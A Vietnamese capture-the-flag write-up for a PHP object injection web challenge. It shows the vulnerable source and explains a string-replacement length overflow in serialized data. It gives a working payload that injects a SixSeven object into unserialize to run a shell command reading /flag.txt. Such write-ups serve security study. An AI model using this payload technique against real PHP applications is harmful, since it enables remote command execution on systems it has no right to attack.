# Slopped Wishing Well Revenged
| Competition | WannaGame Freshman 2026 |
|:-:|:-:|
| Category | Web Exploitation |
| Vulnerability | PHP Object Injection |
## Solution

Source code của web có class **SixSeven** có thể chạy command nên cần khai thác class này
```php
class SixSeven {
    public $data = null;

    public function __construct($data = null) {
        $this->data = $data;
    }

    public function __destruct() {
        if (
            is_array($this->data) &&
            isset($this->data['params'], $this->data['command']) &&
            $this->data['params'] === 'loveiswar'
        ) {
            system($this->data['command']);
        }
    }
}
```

Trang web sử dụng hàm  `unserialize` mà hàm này có lỗ hỏng nổi tiếng là **PHP Object Injection**
```php
$output = unserialize($wishData);
```
Với class **Wish** có `name` là **admin** và `wish` là **president**, hàm `serialize` sẽ tạo ra chuỗi có format là `data:length:name` như sau
```php
O:4:"Wish":2:{s:4:"name";s:5:"admin";s:4:"wish";s:9:"president";}
```
Mỗi khi `name` hoặc `wish` của class **Wish** chứa `devobass`, nó sẽ bị thay thế bởi `idontlikethis`
```php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $name = (string) ($_POST['name'] ?? '');
    $wish = (string) ($_POST['wish'] ?? '');

    if (strpos($name . $wish, 'S:') !== false) {
        $error = 'Unsupported serialization format.';
    } else {
        $wishData = serialize(new Wish($name, $wish));

        # I dont like devobass
        $wishData = str_replace('devobass', 'idontlikethis', $wishData);

        try {
            $output = unserialize($wishData);
        } catch (Throwable $exception) {
            $error = $exception->getMessage();
        }

        if ($output === false) {
            $error = 'Who are you? :(';
        }
    }
}
```
Code chỉ thay thế chuỗi đã bị **serialize** nhưng `devobass` có độ dài là 8, `idontlikethis` có độ dài là 13

⟹ Có thể khai thác bằng cách nhập `devobass` nhiều nhất sao cho có thể chèn class **SixSeven** vào phần bị tràn để chạy command

Đọc file `Dockerfile` thấy flag nằm ở /flag.txt
```
FROM php:7.4-apache

WORKDIR /var/www/html
COPY index.php ./index.php
COPY flag.txt /flag.txt

EXPOSE 80
```
Đọc điều kiện để class **SixSeven** có thể chạy command, ta tạo chuỗi **serialize** bằng đoạn code **PHP** sau

```php
<?php
class SixSeven {
    public $data = null;

    public function __construct($data = null) {
        $this->data = $data;
    }

    public function __destruct() {
        if (
            is_array($this->data) &&
            isset($this->data['params'], $this->data['command']) &&
            $this->data['params'] === 'loveiswar'
        ) {
            system($this->data['command']);
        }
    }
}
$x=new SixSeven;
$x->data['params']='loveiswar';
$x->data['command']='cat /flag.txt';
echo serialize($x);
?>
```

Chuỗi serialize:
```
O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}
```

Ta cần tạo payload để nhập vào `name` với phần bị tràn là:
```
";s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}}
```

Chuỗi này có độ dài là 115. Gọi x là số lần lặp lại chuỗi `devobass`. Để web có thể đọc hết phần bị tràn ở phía ngoài string, ta có 8x + 115 ≤ 13x ⇔ x ≥ 23

Vậy ta tạo payload:
```
[devobassx23]";s:4:"wish";O:8:"SixSeven":1:{s:4:"data";a:2:{s:6:"params";s:9:"loveiswar";s:7:"command";s:13:"cat /flag.txt";}}}
```

<img width="736" height="552" alt="image" src="assets/img1.png" />

## Flag
```
W1{hacked_by_devobass_ahrial_bi_lo_flag_sieu_oc_cho}
```
